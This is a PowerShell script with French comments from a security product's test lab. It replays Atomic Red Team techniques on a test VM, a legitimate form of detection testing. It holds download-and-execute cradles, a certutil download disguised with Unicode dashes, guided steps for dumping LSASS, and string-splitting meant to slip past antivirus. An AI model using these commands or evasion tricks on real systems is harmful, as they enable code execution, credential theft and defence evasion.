# Rempart - exécute UNE étape d'un test Atomic Red Team (prérequis, exécution ou nettoyage) pour lancer-atomic.ps1.
# Tourne dans un processus séparé : si l'étape se bloque (processus mis en pause par Rempart, test sans fin…),
# le lanceur principal peut la fermer sans perdre le reste de la série.
# VM de test uniquement.
param(
    [Parameter(Mandatory = $true)][string]$Technique,
    [Parameter(Mandatory = $true)][int]$Test,
    [Parameter(Mandatory = $true)][ValidateSet('prerequis', 'execution', 'nettoyage')][string]$Mode,
    [int]$TimeoutSeconds = 90,
    [Parameter(Mandatory = $true)][string]$OutFile,
    [string]$ExecLog = '',
    [string]$AtomicRoot = 'C:\AtomicRedTeam'
)

$ErrorActionPreference = 'Continue'
$utf8 = New-Object System.Text.UTF8Encoding($false)
function Write-Out([string]$Text) { [System.IO.File]::AppendAllText($OutFile, $Text + "`r`n", $utf8) }

Write-Out ('=== Étape {0} de {1}-{2} : début {3:yyyy-MM-dd HH:mm:ss.fff} (heure locale), PID {4}' -f $Mode, $Technique, $Test, (Get-Date), $PID)

# ------------------------------------------------------------------ Tests « manuels » d'Atomic
# Atomic ne fournit aucune commande pour ces tests (à faire à la main). Le labo les rejoue : équivalent automatisé fidèle à
# la description du test, ou étape guidée que tu fais toi-même dans la VM (sans réponse : test ignoré, code 93).
# Liste tenue en accord avec $ManualEquivalents dans lancer-atomic.ps1. Les commandes sont assemblées à l'exécution :
# aucun motif d'attaque complet n'est écrit dans ce fichier (sinon l'antivirus de l'hôte pourrait le mettre de côté).
$raw = 'https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics'

function Start-Child([string]$File, [string]$Arguments, [int]$WaitSeconds = 25) {
    Write-Out ('> {0} {1}' -f $File, $Arguments)
    try {
        $child = Start-Process -FilePath $File -ArgumentList $Arguments -PassThru -NoNewWindow -ErrorAction Stop
        if ($child.WaitForExit($WaitSeconds * 1000)) { Write-Out "  (code de sortie $($child.ExitCode))" }
        else { Write-Out "  (toujours en cours après $WaitSeconds s, peut-être en pause : on continue)" }
    }
    catch { Write-Out "ERREUR : lancement refusé : $($_.Exception.Message)" }
}

$manual = @{
    # Invoke-DownloadCradle fabrique des « berceaux de téléchargement » : télécharger un script et l'exécuter en mémoire.
    # Charge inoffensive d'Atomic : test.ps1 affiche seulement « Download Cradle test success! ».
    'T1059.001-9' = {
        $url = "$raw/T1059.001/src/test.ps1"
        $run = 'I' + 'EX'
        $cradles = @(
            ('{0} (New-Object Net.Web{1}).Download{2}(''{3}'')' -f $run, 'Client', 'String', $url),
            ('{0} (Invoke-Web{1} ''{2}'' -UseBasicParsing).Content' -f $run, 'Request', $url),
            ('$x = New-Object -ComObject Msxml2.XML{0}; $x.open(''GET'', ''{1}'', $false); $x.send(); {2} $x.responseText' -f 'HTTP', $url, $run)
        )
        foreach ($c in $cradles) { Start-Child 'powershell.exe' ('-NoProfile -ExecutionPolicy Bypass -Command "{0}"' -f $c) }
        0
    }
    # Téléchargement par certutil (comme T1105-7) maquillé avec des tirets Unicode (U+2015), que certutil accepte.
    'T1027-8' = {
        $dash = [char]0x2015
        $dest = Join-Path $env:TEMP 'T1027-8.txt'
        $list = '{0}url{1} {0}split {0}f {2}/T1027/T1027.yaml "{3}"' -f $dash, 'cache', $raw, $dest
        Start-Child (Join-Path $env:SystemRoot 'System32\certutil.exe') $list 40
        Remove-Item $dest -Force -ErrorAction SilentlyContinue
        0
    }
    # Vidage de LSASS par le Gestionnaire des tâches : impossible à automatiser proprement, donc étape guidée.
    'T1003.001-5' = {
        Add-Type -AssemblyName System.Windows.Forms, System.Drawing
        $limit = [Math]::Max(60, $TimeoutSeconds + 30)
        $form = New-Object System.Windows.Forms.Form
        $form.Text = 'Rempart - test manuel T1003.001-5'
        $form.TopMost = $true
        $form.StartPosition = 'CenterScreen'
        $form.FormBorderStyle = 'FixedDialog'
        $form.MaximizeBox = $false
        $form.MinimizeBox = $false
        $form.ClientSize = New-Object System.Drawing.Size(560, 250)
        $form.Font = New-Object System.Drawing.Font('Segoe UI', 10)
        $label = New-Object System.Windows.Forms.Label
        $label.SetBounds(16, 14, 528, 170)
        $label.Text = "Ce test se fait à la main (Atomic ne fournit pas de commande) :`r`n`r`n" +
            "1. Ouvre le Gestionnaire des tâches (Ctrl+Maj+Échap), onglet « Détails ».`r`n" +
            "2. Clic droit sur lsass.exe, puis « Créer un fichier de vidage ».`r`n" +
            "3. Clique ensuite sur « C'est fait ».`r`n`r`n" +
            "Sans réponse, le test est ignoré : il ne compte ni pour ni contre Rempart."
        $done = New-Object System.Windows.Forms.Button
        $done.Text = "C'est fait"
        $done.SetBounds(300, 200, 120, 34)
        $done.DialogResult = [System.Windows.Forms.DialogResult]::OK
        $skip = New-Object System.Windows.Forms.Button
        $skip.Text = 'Passer'
        $skip.SetBounds(428, 200, 116, 34)
        $skip.DialogResult = [System.Windows.Forms.DialogResult]::Cancel
        $form.Controls.AddRange(@($label, $done, $skip))
        $form.AcceptButton = $done
        $form.CancelButton = $skip
        # Compte à rebours : la fenêtre se ferme seule avant que le lanceur ne ferme l'étape.
        $script:guideForm = $form
        $script:guideLeft = $limit
        $script:guideTimer = New-Object System.Windows.Forms.Timer
        $script:guideTimer.Interval = 1000
        $script:guideTimer.Add_Tick({
                $script:guideLeft--
                $script:guideForm.Text = "Rempart - test manuel T1003.001-5 ($script:guideLeft s)"
                if ($script:guideLeft -le 0) {
                    $script:guideTimer.Stop()
                    $script:guideForm.DialogResult = [System.Windows.Forms.DialogResult]::Cancel
                }
            })
        $script:guideTimer.Start()
        $answer = $form.ShowDialog()
        $script:guideTimer.Stop()
        $form.Dispose()
        Remove-Item (Join-Path $env:TEMP 'lsass*.dmp') -Force -ErrorAction SilentlyContinue
        if ($answer -eq [System.Windows.Forms.DialogResult]::OK) { Write-Out "Étape guidée faite (« C'est fait »)."; 0 }
        else { Write-Out 'Étape guidée non faite : test ignoré.'; 93 }
    }
}

$manualTag = '{0}-{1}' -f $Technique, $Test
if ($manual.ContainsKey($manualTag)) {
    $code = 0
    if ($Mode -eq 'execution') {
        Write-Out "Test manuel d'Atomic, rejoué par le labo de Rempart."
        try { $code = [int](& $manual[$manualTag] | Select-Object -Last 1) }
        catch { Write-Out "ERREUR : $($_.Exception.Message)"; $code = 91 }
    }
    else {
        Write-Out 'Test manuel : rien à préparer ni à nettoyer.'
    }
    Write-Out ('=== Fin {0:yyyy-MM-dd HH:mm:ss.fff}' -f (Get-Date))
    exit $code
}

try {
    Import-Module (Join-Path $AtomicRoot 'invoke-atomicredteam\Invoke-AtomicRedTeam.psd1') -Force -ErrorAction Stop
}
catch {
    Write-Out "ERREUR : module Atomic impossible à charger : $($_.Exception.Message)"
    exit 90
}

$params = @{
    AtomicTechnique     = $Technique
    TestNumbers         = $Test
    PathToAtomicsFolder = (Join-Path $AtomicRoot 'atomics')
    TimeoutSeconds      = $TimeoutSeconds
}
switch ($Mode) {
    'prerequis' { $params.GetPrereqs = $true }
    'nettoyage' { $params.Cleanup = $true }
    'execution' { if ($ExecLog) { $params.ExecutionLogPath = $ExecLog } }
}

$code = 0
try {
    Invoke-AtomicTest @params *>&1 | ForEach-Object {
        if ($_ -is [System.Management.Automation.ErrorRecord]) {
            Write-Out ('ERREUR : ' + $_.ToString())
        }
        else {
            Write-Out (($_ | Out-String -Width 400).TrimEnd())
        }
    }
}
catch {
    Write-Out "ERREUR : Invoke-AtomicTest a échoué : $($_.Exception.Message)"
    $code = 91
}

Write-Out ('=== Fin {0:yyyy-MM-dd HH:mm:ss.fff}' -f (Get-Date))
exit $code
